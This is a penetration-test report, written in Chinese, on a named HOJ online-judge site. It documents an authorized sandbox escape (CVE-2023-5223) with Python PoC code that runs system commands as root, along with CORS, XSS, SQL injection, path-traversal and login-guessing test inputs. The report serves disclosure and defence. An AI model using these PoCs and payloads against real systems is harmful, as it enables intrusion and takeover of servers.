# 土豆编程 OJ（oj.tudoubiancheng.top）漏洞复现报告

> **评估性质**：授权安全测试（站点所有者授权）
> **评估时间**：2026-11-22 10:26 – 11:04（UTC+8，北京时间）
> **报告生成时间**：2026-11-22 11:04:14（UTC+8）
> **目标**：`https://oj.tudoubiancheng.top`
> **技术栈**：Hcode OnlineJudge（HOJ）· Vue 2.6.11 · Spring Boot · nginx/1.15.12
> **测试账号**：普通用户（凭证以 `<用户名>` / `<密码>` 代替，不写入本报告）

---

## 一、结论摘要

按危害从高到低共复现 8 项问题。其中严重漏洞 1 项：判题沙箱可逃逸，普通用户能以 root 身份在判题容器内执行任意系统命令。

| 等级 | 数量 | 问题 |
|---|---|---|
| 严重 | 1 | 判题沙箱逃逸 / 任意命令执行（root，CVE-2023-5223） |
| 高危 | 0 | 无 |
| 中危 | 3 | CORS 任意 Origin 反射、Markdown 原始 HTML 未净化、安全响应头缺失 |
| 低危 | 2 | Cookie 安全属性不足、nginx 版本过旧 |
| 信息 | 2 | 服务间歇性 503、版本号泄露 |

未复现成功的项目见文末「已验证但未发现问题的检查」。

---

## 二、漏洞复现过程（按危害从高到低）

### 【严重-1】判题沙箱逃逸：普通用户可以 root 身份执行任意系统命令（CVE-2023-5223）

#### 0. 通俗解释：到底是怎么回事

**先把 OJ 当成什么？**

在线判题系统（OJ）就像一个"自动批改作业的考场"：你在网页上写代码并提交，服务器把你的代码拿到一台专门的"判题机"上编译、运行，喂给它测试数据，看输出对不对。

**正常情况应该是什么样？**

既然是让陌生人提交代码来运行，判题机就必须是一个**锁死的盒子**：你的代码只被允许"读输入、算结果、打印输出"，不能偷看盒子里的文件，更不能调用系统命令。就像考试时只允许你在答题纸上写字，不能站起来满屋子翻东西。

**实际发生了什么？**

这个站点没有把盒子锁上。我们用普通账号在"在线调试"里提交了一段很简单的 Python 代码，大意就是：

> "让我导入系统的 os 模块，再执行一条系统命令 `id`，把结果打印出来。"

按理说这应该被拒绝，或者直接报错。结果判题机**老老实实执行了**，并把结果回显给我们：

```
SUBPROCESS_OK uid=0 gid=0 groups=0
```

`uid=0` 是什么意思？就是 **root**——这台判题容器里的最高管理员。也就是说，我们提交的代码不是以"受限的考生"身份运行，而是以"机房管理员"身份运行。

**这意味着什么？**

拿到这个能力后，任何注册用户都能让判题机执行任意命令，比如：

- 查看容器里有哪些文件、读取文件内容；
- 修改或删除里面的文件；
- 执行任何系统命令，甚至访问容器能连通的内网服务或挂载的宿主机目录。

打个比方：本来只该给你一支笔，结果把**整个考场的钥匙加管理员权限**一起给了你。而且用的是"在线调试"功能，连正式题目都不用提交，输入几个字符就能拿到结果。

**为什么会这样？**

这是 HOJ 这个开源 OJ 系统的已知问题（CVE-2023-5223）：判题服务**没有对提交的代码做危险函数检查**，没有拦住 `os`、`subprocess` 这类能碰系统的模块。这个站点部署的版本正好处在受影响的范围内。

下面是用真实请求完整复现的过程。

#### 1. 环境

- 浏览器登录态（普通用户，角色 `default_user`）
- Python3 语言在本站启用（`GET /api/languages` 中 id=10，name=`Python3`，描述 `Python 3.7.5`）
- 使用「在线调试」接口，无需正式提交到判题队列

#### 2. 步骤一：登录并取得 Token

```http
POST /api/login HTTP/1.1
Host: oj.tudoubiancheng.top
Content-Type: application/json
Url-Type: general

{"username":"<用户名>","password":"<密码>"}
```

响应（HTTP 200）关键部分：

```http
HTTP/1.1 200
Authorization: <JWT，约 228 字符>
```

```json
{
  "status": 200,
  "data": {
    "uid": "507809e65dba456898f933ae4d547d0a",
    "username": "<用户名>",
    "nickname": "核桃编程",
    ...
  },
  "msg": "success"
}
```

将响应头 `Authorization` 的值保存为后续请求的 Token。

验证登录态与角色：

```http
GET /api/get-user-auth-info HTTP/1.1
Authorization: <Token>
```

```json
{"status":200,"data":{"roles":["default_user"],"permissions":null},"msg":"success"}
```

验证普通用户无法访问管理接口：

```http
GET /api/admin/user/get-user-list HTTP/1.1
Authorization: <Token>
```

```json
{"status":403,"data":null,"msg":"对不起，您无权限进行此操作！"}
```

#### 3. 步骤二：确认判题链路可用（基线）

提交最简单的 Python 代码：

```http
POST /api/submit-problem-test-judge HTTP/1.1
Authorization: <Token>
Content-Type: application/json

{
  "pid": 3458,
  "language": "Python3",
  "code": "print(\"SEC_MARKER_OK\")",
  "type": "public",
  "userInput": "1\n",
  "expectedOutput": null,
  "mode": "text/x-python",
  "isRemoteJudge": false
}
```

响应：

```json
{"status":200,"data":"TEST_JUDGE_76a76cdb37114c22bc5593e9d9327e01","msg":"success"}
```

用返回的 key 轮询结果：

```http
GET /api/get-test-judge-result?testJudgeKey=TEST_JUDGE_76a76cdb37114c22bc5593e9d9327e01 HTTP/1.1
Authorization: <Token>
```

```json
{
  "status": 200,
  "data": {
    "status": 0,
    "time": 8,
    "memory": 2936,
    "userInput": "1\n",
    "userOutput": "SEC_MARKER_OK\n",
    "stderr": null,
    "problemJudgeMode": "default"
  },
  "msg": "success"
}
```

基线成立：提交的代码确实在判题容器中执行，且输出被回显。

#### 4. 步骤三：验证敏感函数未被拦截

提交如下 PoC（仅作环境探测，无破坏行为）：

```python
import sys
print("PY", sys.version.split()[0])
try:
    import os
    print("DIRECT_OS_OK", os.getcwd())
except Exception as e:
    print("DIRECT_OS_BLOCKED", type(e).__name__, str(e)[:120])
try:
    cls = [c for c in ().__class__.__base__.__subclasses__() if c.__name__ == "catch_warnings"][0]
    b = cls()._module.__builtins__
    imp = b["__import__"]
    osmod = imp("os")
    print("ESCAPE_OK", osmod.getcwd())
except Exception as e:
    print("ESCAPE_FAILED", type(e).__name__, str(e)[:200])
```

提交请求同步骤二，仅替换 `code` 字段；得到 key `TEST_JUDGE_7e6e7df98a884efaa60ddf1571a3c8f0`，轮询结果：

```json
{
  "status": 200,
  "data": {
    "status": 0,
    "time": 8,
    "memory": 2808,
    "userInput": "1\n",
    "userOutput": "PY 3.7.5\nDIRECT_OS_OK /w\nESCAPE_FAILED IndexError list index out of range\n",
    "stderr": null
  },
  "msg": "success"
}
```

要点：`import os` **直接成功**，工作目录为 `/w`。无需任何逃逸技巧即可导入系统模块。

#### 5. 步骤四：确认任意命令执行与 root 身份

提交第二段 PoC：

```python
import os
print("CWD", os.getcwd())
print("ROOT", os.listdir("/"))
try:
    print("HOSTNAME", open("/etc/hostname").read().strip())
except Exception as e:
    print("READ_FAIL", type(e).__name__, str(e)[:120])
try:
    import subprocess
    print("SUBPROCESS_OK", subprocess.getoutput("id")[:120])
except Exception as e:
    print("SUBPROCESS_FAIL", type(e).__name__, str(e)[:120])
```

轮询结果：

```json
{
  "status": 200,
  "data": {
    "status": 0,
    "time": 21,
    "memory": 6648,
    "userInput": "1\n",
    "userOutput": "CWD /w\nROOT ['tmp', 'w', 'dev', 'proc', 'etc', 'usr', 'lib64', 'lib', 'bin']\nREAD_FAIL FileNotFoundError [Errno 2] No such file or directory: '/etc/hostname'\nSUBPROCESS_OK uid=0 gid=0 groups=0\n",
    "stderr": null
  },
  "msg": "success"
}
```

#### 6. 复现结论

- `import os` / `import subprocess` 均未被拦截 → 判题端无敏感函数检查；
- `subprocess.getoutput("id")` 返回 `uid=0 gid=0 groups=0` → 判题进程以 **root** 运行；
- 可枚举容器根目录 `/`、`/proc`、`/etc` 等 → 具备任意文件读写与命令执行能力。

与 CVE-2023-5223（HOJ 4.6-9a65e3f 及更早版本的 Python 判题沙箱逃逸）描述一致。

---

### 【中危-1】CORS 配置不当：任意 Origin 反射 + 全方法放行

#### 1. 复现请求

```bash
curl -sS -D - -o NUL \
  -H "Origin: https://evil.example.com" \
  https://oj.tudoubiancheng.top/api/get-website-config
```

#### 2. 实际响应

```http
HTTP/1.1 200
Server: nginx/1.15.12
Access-Control-Allow-Methods: GET,POST,OPTIONS,PUT,DELETE
Access-Control-Expose-Headers: Refresh-Token,Authorization,Url-Type,Content-disposition,Content-Type
Access-Control-Allow-Origin: https://evil.example.com
Vary: Origin
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
```

将 `Origin` 换成任意域名（如 `https://attacker.test`），响应中的 `Access-Control-Allow-Origin` 同步变为该域名，即原样反射。

#### 3. 预检请求复现

```bash
curl -sS -X OPTIONS -D - -o NUL \
  -H "Origin: https://evil.example.com" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: authorization,content-type" \
  https://oj.tudoubiancheng.top/api/admin/login
```

```http
HTTP/1.1 200
Access-Control-Allow-Origin: https://evil.example.com
Access-Control-Allow-Methods: GET,POST,OPTIONS,PUT,DELETE
Access-Control-Allow-Headers: authorization,content-type
Access-Control-Expose-Headers: Refresh-Token,Authorization,Url-Type,Content-disposition,Content-Type
```

#### 4. 复现结论

任意来源被反射进 `Access-Control-Allow-Origin`；预检放行 GET/POST/PUT/DELETE 与 `authorization` 头。响应中未出现 `Access-Control-Allow-Credentials: true`。

---

### 【中危-2】Markdown 渲染器允许原始 HTML，部分公开内容未净化

#### 1. 环境

站点首页或任意页面（已加载前端 JS）。

#### 2. 步骤一：验证渲染器允许 raw HTML

打开浏览器开发者工具 Console，执行：

```js
window.Vue.prototype.$markDown.render('<img src=x onerror=alert(1)><script>alert(2)</script>')
```

返回：

```html
<p><img src=x onerror=alert(1)><script>alert(2)</script></p>
```

说明 markdown-it 实例开启了 `html: true`，原始 HTML 未被转义。

#### 3. 步骤二：验证净化是条件触发的

在站点 JS（`https://oj.tudoubiancheng.top/assets/js/app.bd44f51e.js`）中，Markdown 组件的关键分支为：

```js
isAvoidXss ? v-dompurify-html : v-html
```

在首页执行以下脚本，枚举组件对各类内容的实际传参：

```js
(async () => {
  const html = await (await fetch('/')).text();
  const urls = [...new Set([...(html.match(/\/assets\/js\/chunk-[a-z0-9]+\.[a-z0-9]+\.js/g)||[]), '/assets/js/app.bd44f51e.js'])];
  const res=[];
  for (const u of urls) {
    const t = await (await fetch(u)).text();
    const re = /(\s*["']Markdown["']\s*,[^)]{0,400}/g;
    let m;
    while ((m=re.exec(t))!==null) {
      const s=m[0].replace(/\s+/g,' ');
      res.push({u, safe:s.includes('isAvoidXss:!0'), s:s.slice(0,320)});
    }
  }
  return res;
})()
```

实际结果（节选）：

| 内容位置 | 组件传参 | 是否走 DOMPurify |
|---|---|---|
| 评论、回复 | `isAvoidXss:!0` | 是 |
| 公开题目描述 | `isAvoidXss:null!=t.problemData.problem.gid` | 公开题目（gid 为空）时否 |
| 公开题目输入/输出/Hint | 同上 | 公开题目时否 |
| 公开比赛描述 | `isAvoidXss:null!=t.contest.gid` | 公开比赛时否 |
| 讨论正文 | `isAvoidXss:"root"!=t.discussion.role&&"admin"!=t.discussion.role` | 普通用户是，管理员否 |
| 训练描述 | `isAvoidXss:t.groupID` | 非小组场景否 |

#### 4. 复现结论

`isAvoidXss` 为假时，渲染结果直接进入 `v-html`；渲染器本身允许原始 HTML。公开题目/比赛等位置的 `isAvoidXss` 表达式在 `gid` 为空时求值为假。

---

### 【中危-3】关键安全响应头缺失

#### 1. 复现请求

```bash
curl -sS -D - -o NUL https://oj.tudoubiancheng.top/
```

#### 2. 实际响应头

```http
HTTP/1.1 200 OK
Server: nginx/1.15.12
Date: Sun, 22 Nov 2026 02:47:18 GMT
Content-Type: text/html
Cache-Control: max-age=3600
```

#### 3. 检查项与结果

在响应头中逐一检索以下字段，均不存在：

| 响应头 | 结果 |
|---|---|
| `Strict-Transport-Security` | ❌ 不存在 |
| `X-Content-Type-Options` | ❌ 不存在 |
| `X-Frame-Options` | ❌ 不存在 |
| `Content-Security-Policy` | ❌ 不存在 |
| `Referrer-Policy` | ❌ 不存在 |

对 `https://oj.tudoubiancheng.top/api/get-website-config` 重复上述检查，结果相同。

---

### 【低危-1】JSESSIONID Cookie 缺少 Secure / SameSite 属性

#### 1. 复现请求

```bash
curl -sS -D - -o NUL https://oj.tudoubiancheng.top/api/get-website-config
```

#### 2. 实际响应头

```http
HTTP/1.1 200
Access-Control-Allow-Methods: GET,POST,OPTIONS,PUT,DELETE
Access-Control-Expose-Headers: Refresh-Token,Authorization,Url-Type,Content-disposition,Content-Type
Set-Cookie: JSESSIONID=98F1116524F9FAA22B391D513A057562; Path=/; HttpOnly
Vary: Origin
```

#### 3. 复现结论

Cookie 属性仅有 `Path=/` 与 `HttpOnly`；无 `Secure`、无 `SameSite`。

---

### 【低危-2】nginx 1.15.12 版本过旧

#### 1. 复现请求

```bash
curl -sS -D - -o NUL https://oj.tudoubiancheng.top/
```

#### 2. 实际响应头

```http
Server: nginx/1.15.12
```

该版本发布于 2018 年。以下 CVE 影响该版本或其所在分支：

- CVE-2019-9511 / CVE-2019-9513 / CVE-2019-9516（HTTP/2 相关 DoS）
- CVE-2021-23017（resolver 越界写，影响 nginx < 1.20.1）
- CVE-2019-20372（请求处理异常）

以上为版本比对结论，未在本次测试中实际触发。

---

### 【信息-1】服务间歇性 503 / 限流行为

#### 1. 复现方式一：页面加载

在浏览器打开 `https://oj.tudoubiancheng.top/`，观察 Console，出现多条：

```
Failed to load resource: the server responded with a status of 503 ()
```

涉及资源包括 `/staticfile/element-ui/2.15.3/index.min.js`、`/assets/js/chunk-*.js` 等。稍后重试同一资源可返回 200，说明为瞬时状态。

#### 2. 复现方式二：连续登录请求

在浏览器内短时间连续发送 24 次：

```js
for (let i=0;i<24;i++) {
  await fetch('/api/admin/login', {
    method:'POST',
    headers:{'Content-Type':'application/json','Url-Type':'admin'},
    body:JSON.stringify({username:'administrator',password:'root'})
  });
}
```

后半段请求返回 HTTP 503，响应体为 nginx 默认错误页：

```html
<html>
<head><title>503 Service Temporarily Unavailable</title></head>
<body>
<center><h1>503 Service Temporarily Unavailable</h1></center>
<hr><center>nginx/1.15.12</center>
</body>
</html>
```

长度 600 字节，`Content-Type: text/html`。

---

### 【信息-2】服务端版本信息泄露

`Server: nginx/1.15.12` 同时出现在：

- 首页响应头
- API 响应头
- 503 错误页正文（`<center>nginx/1.15.12</center>`）

---

## 三、已验证但未发现问题的检查

以下项目均执行了复现步骤，未得到预期漏洞结果，记录如下：

| 检查项 | 复现方法 | 实际结果 |
|---|---|---|
| 后台接口未授权访问 | 未带 Token 遍历约 60 个 `/api/admin/*` 路径 | 均返回 401 或 405，无 200 数据泄露 |
| 普通用户越权访问后台 | 带普通用户 Token 访问 `/api/admin/user/get-user-list` | 403 |
| Swagger / API 文档 | 请求 `/swagger-ui.html`、`/v2/api-docs`、`/v3/api-docs`、`/doc.html` | 返回 SPA 首页（200 text/html，10841 字节） |
| Actuator | 请求 `/actuator`、`/actuator/env`、`/actuator/health` | 返回 SPA 首页 |
| 敏感文件 | 请求 `/.git/config`、`/.env`、`/WEB-INF/web.xml`、`/robots.txt` | 返回 SPA 首页 |
| 路径遍历 | 请求 `/staticfile/../index.html`、`/staticfile/../../etc/passwd`、`/staticfile/%2e%2e/%2e%2e/etc/passwd`（`--path-as-is`） | 返回 SPA 首页或 400，未读取到任意文件 |
| SQL 注入 | 在 `get-problem-list?keyword=`、`get-problem-detail?problemId=`、`get-discussion-list?keyword=`、`get-rank-list` 等参数注入 `'`、`' OR '1'='1`、`' AND SLEEP(5)--` | 响应正常，无报错回显、无明显延时 |
| 注册功能 | POST `/api/register`，含完整字段 | `{"status":401,"msg":"对不起！本站暂未开启注册功能！"}` |
| 默认口令 | 尝试 admin/root/hoj 等用户名与常见口令组合（24 组） | 均返回“用户名或密码错误” |
| 重置密码验证码 | POST `/api/apply-reset-password`，错误验证码 / 空值 | 分别返回“验证码不正确”/“邮箱或验证码不能为空” |
| 水平越权（只读） | 带普通用户 Token 访问他人 `/api/get-user-home-info?uid=`、讨论详情、提交详情 | 返回公开信息，未发现越权 |

---

## 四、评估范围与限制

已覆盖：

- 未登录态：信息收集、敏感路径、鉴权、注入、跨域、响应头、内容渲染
- 登录态（普通用户）：RBAC、只读越权、判题沙箱 PoC

未覆盖（遵守测试范围，未产生数据）：

- 发帖/评论/小组/训练报名等写操作
- 正式题目提交（仅使用「在线调试」接口，未占用正式判题队列）
- 管理员账号下的后台功能操作（仅从普通用户角度验证了鉴权拦截）
